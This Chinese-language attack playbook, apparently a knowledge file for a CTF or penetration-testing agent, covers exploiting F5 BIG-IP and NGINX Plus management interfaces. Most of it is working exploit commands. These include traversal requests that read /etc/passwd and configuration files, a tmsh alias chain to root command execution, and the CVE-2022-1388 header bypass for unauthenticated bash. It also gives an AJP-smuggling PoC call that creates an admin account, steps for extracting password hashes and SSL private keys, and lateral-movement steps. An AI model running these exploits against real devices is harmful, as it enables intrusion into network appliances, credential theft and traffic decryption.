---
title: F5 BIG-IP 与 NGINX Plus 设备面：TMUI 穿越、iControl REST 未授权与 AJP 走私
categories: ["web"]
topics: ["F5 BIG-IP TMUI", "iControl REST 未授权", "CVE-2020-5902", "CVE-2022-1388", "AJP 请求走私", "NGINX Plus API"]
signals: ["BIG-IP 登录页", "/tmui/login.jsp", "/mgmt/tm/util/bash", "BIGipServer 持久化 cookie", "X-WA-Info", "nginx-plus /api/"]
load_when: 443/8443 出现 BIG-IP 登录页、/tmui/ 或 /mgmt/ 路径返回 JSON 或 401，或响应里出现 BIGipServer/F5 持久化 cookie 时加载
---

# F5 BIG-IP 与 NGINX Plus 设备面：TMUI 穿越、iControl REST 未授权与 AJP 走私

> **适用版本**：BIG-IP 11.6.x–17.1.x（TMUI/iControl REST 全系）；NGINX Plus R15–R33（`/api/` 版本化 REST）
> **最后更新**：2026-12-06
> **覆盖**：设备面指纹、CVE-2020-5902 分号路径穿越、CVE-2022-1388 hop-by-hop 头绕过、CVE-2021-22986 未授权 bash、CVE-2023-46747 AJP 走私、配置与凭据落点、NGINX Plus API 信息面
> **参考**：见文末「参考来源」；标注「需实测」的条目未在本地靶场复现，CTF 中出现多为仿制页

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号分三类，先分清落在哪一面，再决定打哪个 CVE：

1. **管理面 TMUI**：`/tmui/login.jsp` 返回 `BIG-IP` 品牌登录页，HTML 里出现 `F5 Networks`、`tmui`、`form_page.jsp`；根路径 302 到 `/tmui/`。
2. **iControl REST 面**：`/mgmt/shared/echo` 或 `/mgmt/tm/sys/version` 返回 JSON，含 `"kind":"tm/shared/echo"`、`"selfLink"`、`"version":"16.1.3"`。
3. **数据面（经它转发）**：响应 `Set-Cookie: BIGipServer<pool>=...`（cookie 持久化）或 `TS*` 之外的 F5 特征；这只证明"流量过 BIG-IP"，不代表管理面可达。

5 分钟命令清单（bash，`T` 为目标，管理口常见 443/8443，AJP 8009）：

```bash
T=10.0.0.10
for p in 443 8443 8009 8100 4353 22; do
  timeout 2 bash -c "echo >/dev/tcp/$T/$p" 2>/dev/null && echo "[+] $p open"
done
curl -sk --max-time 4 "https://$T/tmui/login.jsp" | grep -Eo 'BIG-IP|F5 Networks|tmui' | sort -u
curl -sk --max-time 4 "https://$T/mgmt/tm/sys/version" | head -c 600
curl -sk --max-time 4 "https://$T/mgmt/shared/echo" | head -c 300
curl -sk -o /dev/null -w '%{http_code}\n' "https://$T/mgmt/tm/util/bash"
curl -sk --max-time 4 "https://$T/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd" | head -3
```

判读表：

| 现象 | 推断 |
| --- | --- |
| `/mgmt/tm/sys/version` 200 且返回 `version`/`product: BIG-IP` | iControl REST 对外可达，可直接读配置树，接着试 bash 端点 |
| `/mgmt/tm/util/bash` 返回 401 且 body 含 `"code":401,"message":"Authorization failed"` | REST 鉴权正常，转 CVE-2022-1388 头绕过或先拿 token |
| `/mgmt/tm/util/bash` POST 直接返回 `"commandResult"` | CVE-2021-22986 型未授权（或管理员关了鉴权），已 root |
| `fileRead.jsp` 回显 `root:x:0:0` | CVE-2020-5902 命中，`..;/` 未被 httpd 拦 |
| `..;/` 返回 404/400 但 `/tmui/login.jsp` 正常 | 已打补丁或加了 `LocationMatch ";"` workaround |
| 8009 开放且 443 返回 `BIG-IP` 但 TMUI 登录失败 | 走 CVE-2023-46747 AJP 走私造管理员 |
| `/api/9/nginx` 返回 `{"version":"..."}` | NGINX Plus 管理 API 未加 `allow/deny`，可读 upstream 与证书路径 |

## 核心知识点

### 1. 三个面是三个独立进程，别混为一谈

| 面 | 监听 | 前端 | 后端 | 认证 |
| --- | --- | --- | --- | --- |
| TMUI（配置界面） | 443 / 8443（管理口 + self-IP） | Apache httpd | Tomcat（AJP 8009）上的 JSP | httpd `LocationMatch /tmui` + Tomcat session |
| iControl REST | 443 `/mgmt/*` | 同一 httpd | `restjavad`（Java，8100） | `X-F5-Auth-Token`（登录换 token）或 Basic |
| tmsh / bash | 仅本地 | — | `/usr/bin/tmsh` | 需 root/tmui 权限，`/mgmt/tm/util/bash` 是它的 HTTP 包装 |

关键点：**`/mgmt/tm/util/bash` 以 root 执行**，因此任何"能匿名调它"的漏洞都等于直接 root；而 TMUI 的 JSP 只跑在 Tomcat 身份下，需要 `tmsh` alias 才能升到 root。

### 2. CVE-2020-5902：Apache 与 Tomcat 对 `;` 的解析分歧

httpd 用 `LocationMatch` 对 `/tmui` 前缀强制认证，Tomcat 把 `;` 之后当作 **path parameter**（矩阵参数）剥离后再归一化 `..`。于是：

```
请求路径  /tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp
httpd 眼里  /tmui/login.jsp/..;/...   → 前缀匹配 /tmui，但 login.jsp 本身放行
Tomcat 眼里 /tmui/locallb/workspace/fileRead.jsp  → 直接命中受保护 JSP
```

受影响的 workspace 端点：`fileRead.jsp`（任意读）、`fileSave.jsp`（任意写）、`tmshCmd.jsp`（执行 tmsh 命令）、`directoryList.jsp`。版本：11.6.1–11.6.5.1、12.1.0–12.1.5.1、13.1.0–13.1.3.3、14.1.0–14.1.2.5、15.0.0–15.1.0.3；修复 11.6.5.2 / 12.1.5.2 / 13.1.3.4 / 14.1.2.6 / 15.1.0.4。

tmsh 本身能起 shell，所以 RCE 链是"把 `list` 这个动词 alias 成 `bash`"：

```bash
B="https://$T/tmui/login.jsp/..;/tmui/locallb/workspace"
curl -sk "$B/tmshCmd.jsp?command=create+cli+alias+private+list+command+bash"
curl -sk "$B/fileSave.jsp?fileName=/tmp/cmd&content=id;hostname"
curl -sk "$B/tmshCmd.jsp?command=list+/tmp/cmd"     # 以 root 执行 /tmp/cmd
```

官方 workaround 只加一条 `LocationMatch ";"` 时被公开绕过（走 `hsqldb` 与其它编码），所以"能读 `/tmui/login.jsp` 但 `..;/` 404"不等于安全，需再试编码变体。

### 3. CVE-2022-1388：hop-by-hop 头把 token 删掉，鉴权就"降级为内部调用"

httpd 按 RFC 处理 `Connection` 头里列出的字段名——把 `X-F5-Auth-Token` 当作 **hop-by-hop** 头，转发到 restjavad 前删除。restjavad 收不到 token，于是走"无 token"分支，只校验 `Authorization: Basic`；再配合 `Host: 127.0.0.1`（或 `Connection: X-Forwarded-Host` + `X-Forwarded-Host: localhost`）被识别为本地管理请求，直接放行。

```
POST /mgmt/tm/util/bash HTTP/1.1
Host: 127.0.0.1
Authorization: Basic YWRtaW46            # 任意密码，base64("admin:")
X-F5-Auth-Token: anything
Connection: X-F5-Auth-Token
Content-Type: application/json

{"command":"run","utilCmdArgs":"-c id"}
```

影响 11.6.1–11.6.5、12.1.0–12.1.6、13.1.0–13.1.4、14.1.0–14.1.4、15.1.0–15.1.5、16.1.0–16.1.2；修复 13.1.5 / 14.1.4.6 / 15.1.5.1 / 16.1.2.2 / 17.0.0。要点是**头必须成对**：少了 `Connection` 就不会删 token，少了 `Host/ X-Forwarded-Host` 会被判非本地。

### 4. CVE-2021-22986：restjavad 对 `/mgmt/tm/util/bash` 完全没做鉴权

更早的一版是纯未授权：直接 POST `/mgmt/tm/util/bash`，body 同上，不需要任何头技巧。F5 将其描述为 iControl REST 未授权 RCE，影响 11.6.x–16.0.x 多个分支（精确区间按 F5 公告核对，hotfix 号随分支不同）。**先试这个再试 1388**，成本最低。

### 5. CVE-2023-46747：AJP 走私伪造 `remote_user`，但不是直接打 bash

TMUI 的 Tomcat 走 AJP 8009，httpd 只对 `/tmui` 做认证；构造畸形 `Transfer-Encoding`/`Content-Length` 让 httpd 与 Tomcat 对请求边界理解不同，即可把"带 `remote_user` 属性 + `REMOTEROLE` 头"的请求塞进 Tomcat，从而以管理员身份调用 `/tmui` 的 **创建用户** 接口。Praetorian 明确指出：走私请求**无法携带 POST body**，也**只能路由到 `/tmui`**，不能直达 `/mgmt/tm/util/bash`——所以链路是"走私建管理员 → 正常登录 → 再用 `/mgmt/tm/util/bash` 执行命令"。

### 6. 配置树与凭据落点

`/mgmt/tm/sys/` 下只读即可拿到大量信息：`sys/version`（版本/hotfix）、`sys/clock`、`sys/management-ip`、`sys/provision`、`sys/db/<key>`（全局参数）、`sys/config`（配置加载状态）；`/mgmt/tm/ltm/pool`、`/mgmt/tm/ltm/virtual` 给出后端真实地址——横向的第一手资产表。

文件侧（拿到 fileRead 或 bash 后）：

| 路径 | 内容 |
| --- | --- |
| `/config/bigip.conf` | 全量配置：virtual/pool/monitor、`auth user admin encrypted-password` |
| `/config/bigip_user.conf` | 用户与角色（含 remote 认证配置） |
| `/config/ssl/` | 设备证书与私钥（能解密经过它的 TLS 才叫真拿住） |
| `/var/log/ltm`、`/var/log/audit` | 登录与 tmsh 审计，用于确认是否已被别人打过 |
| `/var/run/` | 运行时 socket/pid，`/var/run/tm` 下有服务状态 |

### 7. NGINX Plus：同一类"管理面裸奔"，但语法完全不同

NGINX Plus 的管理 API 是版本化前缀 `/api/<n>/`：`/api/9/nginx`（版本）、`/api/9/http/upstreams`（后端节点与权重）、`/api/9/http/servers`。默认配置写 `location /api { api write=on; allow 127.0.0.1; deny all; }`，一旦改成 `allow all`，就是信息面 + 配置写面（`POST /api/9/http/upstreams/<name>/servers` 可加节点）；开源 NGINX 只有 `stub_status`。与另两类边界设备的对照：

| 维度 | F5 BIG-IP | Citrix ADC | Fortinet FortiGate |
| --- | --- | --- | --- |
| 管理面 | `/tmui/`、`/mgmt/tm/` | `/nitro/v1/config/`、`/logon/LogonPoint/` | `/api/v2/cmdb/`、`/login` |
| 主线 CVE | 2020-5902 / 2022-1388 / 2023-46747 | 2019-19781 / 2023-3519 / 2023-4966 | 2018-13379 / 2022-40684 / 2023-27997 |
| 攻克主线 | JSP+Tomcat，`;` 解析分歧 | 模板/前缀注入、cookie 走私 | 管理 API 未授权 + 路径穿越 |

## 攻击链与解题流程

### Step 1 指纹与面定位

**目的**：确定是 TMUI、iControl REST 还是仅数据面，避免在错误端口上撞。

**命令**：

```bash
curl -sk "https://$T/tmui/login.jsp" -o /tmp/t.html -w '%{http_code} %{size_download}\n'; grep -o 'BIG-IP' /tmp/t.html | head -1
curl -sk "https://$T/mgmt/tm/sys/version" | python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('kind'),d.get('selfLink'))" 2>/dev/null
curl -sk -X POST "https://$T/mgmt/tm/util/bash" -H 'Content-Type: application/json' -d '{"command":"run","utilCmdArgs":"-c id"}'
```

**失败分支**：
- 443 只回 `BIGipServer` cookie、无 HTML：目标只是链路设备，转向其它资产。
- `/mgmt/*` 404：可能是 8443 或 `/api/mgmt/*` 前缀，换端口/前缀重试。
- 全部 401 且 body 是 `{"code":401}`：转 Step 2 的 CVE-2022-1388 头组合。

### Step 2 打 CVE-2020-5902 读文件

**目的**：用最小代价证明 `..;/` 穿越有效，先读 `/etc/passwd` 再读 `/config/bigip.conf`。

**命令**：

```bash
B="https://$T/tmui/login.jsp/..;/tmui/locallb/workspace"
curl -sk "$B/fileRead.jsp?fileName=/etc/passwd" | head -3
curl -sk "$B/fileRead.jsp?fileName=/config/bigip.conf" | grep -E 'auth user|pool |virtual ' | head -20
```

**失败分支**：
- 404：试 `/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp` 的编码变体（`%2e%2e;/`、`..%3b/`）。
- 200 但空 body：JSP 需要 `fileName` 绝对路径，或目标为 mock 页。
- 504/超时：走 AJP 方向（Step 5）。

### Step 3 升级到 root：alias bash 或 bash 端点

**目的**：从"能读文件"到"能执行命令"，两种入口按可用性二选一。

**命令**：

```bash
# A. CVE-2020-5902 链
curl -sk "$B/tmshCmd.jsp?command=create+cli+alias+private+list+command+bash"
curl -sk "$B/fileSave.jsp?fileName=/tmp/cmd&content=id;uname -a"
curl -sk "$B/tmshCmd.jsp?command=list+/tmp/cmd"

# B. CVE-2021-22986 / CVE-2022-1388 链
curl -sk -X POST "https://$T/mgmt/tm/util/bash" \
  -H 'Host: 127.0.0.1' -H 'Authorization: Basic YWRtaW46' \
  -H 'X-F5-Auth-Token: x' -H 'Connection: X-F5-Auth-Token' \
  -H 'Content-Type: application/json' \
  -d '{"command":"run","utilCmdArgs":"-c id;hostname"}'
```

**失败分支**：
- `tmshCmd` 回 `Syntax Error`：alias 名被占用，换 `list2`/`show` 等未用动词。
- bash 端点回 `"code":400,"message":"command not found"`：`utilCmdArgs` 必须以 `-c ` 开头。
- 回 401 且身体无变化：头组合不生效（中间代理吞了 `Connection`），改用 `X-Forwarded-Host`。

### Step 4 掏配置与凭据

**目的**：拿到池成员、管理网段、SSL 私钥与管理员 hash，供后续横向与流量解密。

**命令**：

```bash
curl -sk "https://$T/mgmt/tm/ltm/pool?\$select=name,members" | python3 -m json.tool | grep -E 'name|address' | head -30
curl -sk "$B/fileRead.jsp?fileName=/config/bigip_user.conf"
curl -sk "$B/fileRead.jsp?fileName=/config/bigip.conf" > /tmp/bigip.conf
grep -E 'encrypted-password|\$6\$' /tmp/bigip.conf
```

**失败分支**：
- JSON 太大被截断：加 `$top=100&$skip=0` 分页。
- 私钥文件 403/无权限：换 bash 端点用 `cat`（root 身份）。
- `encrypted-password` 为 `$6$`：只能离线爆破，CTF 里通常直接给明文或可复用 token。

### Step 5 CVE-2023-46747 AJP 走私建管理员

**目的**：TMUI 认证正常但 AJP 8009 暴露时，绕过登录直接造号。

**命令**：

```bash
# 公开 PoC：CVE-2023-46747.py（ProjectDiscovery）
python3 CVE-2023-46747.py -u https://$T:8443 --create-user ctf:P@ssw0rd123
# 走私成功后正常登录
curl -sk -c /tmp/c.txt -d 'username=ctf&password=P@ssw0rd123&login=Login' https://$T:8443/tmui/login.jsp
curl -sk -b /tmp/c.txt https://$T:8443/mgmt/tm/sys/version
```

**失败分支**：
- 8009 关闭：走私无入口，回到 Step 2/3。
- 走私请求 400：`Transfer-Encoding` 变体与目标 hotfix 不匹配，换 PoC 的 `--variant`。
- 用户建成但登录 401：角色 id 不对，`REMOTEROLE` 需给有效整数（0/100 视版本）。

### Step 6 横向与收尾

**目的**：把设备面转成内网入口：池成员即内网资产，SSL 私钥可解流量，`/var/log/ltm` 可确认是否被他人占据。

**命令**：

```bash
curl -sk "https://$T/mgmt/tm/net/route" | python3 -m json.tool | grep -E 'network|gateway' | head
curl -sk "$B/fileRead.jsp?fileName=/var/log/ltm" | tail -50
```

**失败分支**：
- 路由表为空：设备为单臂模式，改从 pool 成员直接扫。
- 日志被清：以 `sys/db` 与 `bigip.conf` 时间戳判断是否已被清理。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `..;/` 原味穿越 | 未打 2020-5902 补丁 | `fileRead.jsp?fileName=/etc/passwd` 单发即可验证 |
| 编码变体 `%2e%2e;/`、`..%3b/` | workaround 只拦字面 `;` | Tomcat 解码后才归一化，逐种试到 200 |
| `hsqldb` 路径 | 官方单条 `LocationMatch ";"` 生效 | 走 `/tmui/ws/hsqldb` 类路径绕过，需实测目标版本 |
| CVE-2022-1388 头组合 | `/mgmt` 401 但版本 13.x–16.1.2 | `Host: 127.0.0.1` 或 `Connection: X-F5-Auth-Token, X-Forwarded-Host` |
| Token 复用 | 已有一个低权 token | `POST /mgmt/shared/authn/login` 换新 token，`X-F5-Auth-Token` 直接提权（需权限足够） |
| CVE-2021-22986 直打 | 11.6–16.0 未打 hotfix | 无需任何特殊头，body 直接 `utilCmdArgs` |
| AJP 走私（46747） | 8009 可达、TMUI 已修 2020/2022 | 只能到 `/tmui`，先建管理员再正常用 bash 端点 |
| NGINX Plus `/api/` | 配置写成 `allow all` | `GET /api/9/http/upstreams`，写面用 `POST` 加节点 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | ≥7.68 | 所有探测与利用 | 必须 `-k`，设备多为自签证书 |
| nuclei | ≥3.0 | `-id CVE-2020-5902` 模板快速判定 | 模板匹配 `root:` 回显 |
| Metasploit | ≥6.2 | `exploit/linux/http/f5_bigip_tmui_rce` | 只在授权靶场用 |
| python3 | ≥3.8 | 脚本化枚举与 JSON 解析 | 需 `requests` |
| CVE-2023-46747.py | ProjectDiscovery 版 | AJP 走私建号 | 参数随 PoC 更新，先 `--help` |

**脚本 1：只读 Triage（不改目标状态）**

```python
#!/usr/bin/env python3
"""F5/NGINX Plus 只读指纹与信息面收集：python3 f5_triage.py https://10.0.0.10"""
import sys, json, urllib3, requests
urllib3.disable_warnings()

BASE = sys.argv[1].rstrip("/")
S = requests.Session(); S.verify = False; S.timeout = 8
PATHS = ["/tmui/login.jsp", "/mgmt/tm/sys/version", "/mgmt/shared/echo",
         "/mgmt/tm/ltm/pool?$select=name", "/api/9/nginx", "/api/9/http/upstreams"]

for p in PATHS:
    try:
        r = S.get(BASE + p)
    except Exception as e:
        print(f"[-] {p}: {type(e).__name__}"); continue
    body = r.text[:200].replace("\n", " ")
    print(f"[{r.status_code}] {p} len={len(r.text)} :: {body}")
    if p.endswith("sys/version") and r.ok:
        try:
            d = r.json()
            print("    version =", d.get("version"), "| build =", d.get("build"))
        except json.JSONDecodeError:
            print("    [!] 非 JSON，可能是登录页伪装")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 8443 当 443 | 443 无响应，误判"无 TMUI" | 两个端口都跑 Step 1 的 `/tmui/login.jsp` |
| 只看 UI 版本判定补丁 | UI 显示 16.1.3 但实际 hotfix 已修 | `curl /mgmt/tm/sys/version` 看 `build`/`Edition` 字段 |
| `..;/` 一发 404 就放弃 | workaround 生效但仍有变体 | 依次试 `%2e%2e;/`、`..%3b/`、`hsqldb` 路径 |
| 头组合缺一项 | 始终 401，误判"已修" | 分别对比"有/无 `Connection: X-F5-Auth-Token`"的响应差异 |
| 用 `Host: localhost` 而非 `127.0.0.1` | 部分版本只白名单 IP 字面量 | 两种都试，或改 `X-Forwarded-Host` |
| 以为 AJP 走私能直接打 bash | 走私体被丢弃，命令不执行 | 走私后立即 `GET /tmui/...` 看是否已登录态 |
| `utilCmdArgs` 不带 `-c` | 返回 400 或空 `commandResult` | 固定写成 `-c <cmd>`，多命令用 `;` |
| NGINX Plus API 用开源语法 | `/api/` 404，误判无 API | 先用 `nginx -v`/版本页确认是 Plus（R 系列） |

## 进阶方向

- **从配置树做资产测绘**：把 `/mgmt/tm/ltm/pool`、`/mgmt/tm/net/self`、`/mgmt/tm/net/route` 拉全，自动生成本次内网可达网段图，比扫端口快一个数量级。
- **解密流量而非只拿 shell**：`/config/ssl/` 里的私钥 + `bigip.conf` 的 virtual 映射，能把抓到的 TLS 流量还原，这是设备面独有的价值。
- **审计源码找下一个 5902**：TMUI 的 JSP 与 httpd 的 `LocationMatch` 是两套鉴权，任何"前缀匹配 + 后端归一化"的组合都值得复看，思路可平移到其它 JSP 管理面。
- **NGINX Plus 配置审计**：重点看 `api` 块的 `allow/deny`、`api write=on`、以及 `stub_status` 是否对公网开放；写面可比读面危险得多。

## 参考来源

1. CISA AA20-206A：Threat Actor Exploitation of F5 BIG-IP CVE-2020-5902 — https://www.cisa.gov/news-events/cybersecurity-advisories/aa20-206a （访问于 2026-12-06）
2. Altyence CVE 库：CVE-2020-5902 TMUI 路径穿越到未授权 RCE（含受影响版本表与 tmsh alias 链） — https://altyence.com/blog/cve/CVE-2020-5902 （访问于 2026-12-06）
3. VulnCheck：Finding Something New About CVE-2022-1388（原始 PoC 头组合与 `X-Forwarded-Host` 变体） — https://www.vulncheck.com/blog/new-cve-2022-1388 （访问于 2026-12-06）
4. Praetorian：Refresh: Compromising F5 BIG-IP With Request Smuggling（CVE-2023-46747，含"不能直达 bash、只能到 /tmui"的实测结论） — https://www.praetorian.com/blog/refresh-compromising-f5-big-ip-with-request-smuggling-cve-2023-46747 （访问于 2026-12-06）
5. ProjectDiscovery：F5 BIG-IP Unauth RCE via AJP Smuggling（`remote_user`/`REMOTEROLE` 构造细节） — https://projectdiscovery.io/blog/cve-2023-46747-5-big-ip-unauthenticated-rce-via-ajp-smuggling （访问于 2026-12-06）
6. NVD：CVE-2022-1388 记录（CVSS 9.8，受影响产品列表） — https://nvd.nist.gov/vuln/detail/CVE-2022-1388 （访问于 2026-12-06）
7. NVD：CVE-2021-22986 记录（iControl REST 未授权 RCE） — https://nvd.nist.gov/vuln/detail/CVE-2021-22986 （访问于 2026-12-06）
8. NGINX Plus 管理 API 文档（`/api/<version>/` 端点与 `api` 指令） — https://docs.nginx.com/nginx/admin-guide/monitoring/live-activity-monitoring/ （访问于 2026-12-06）
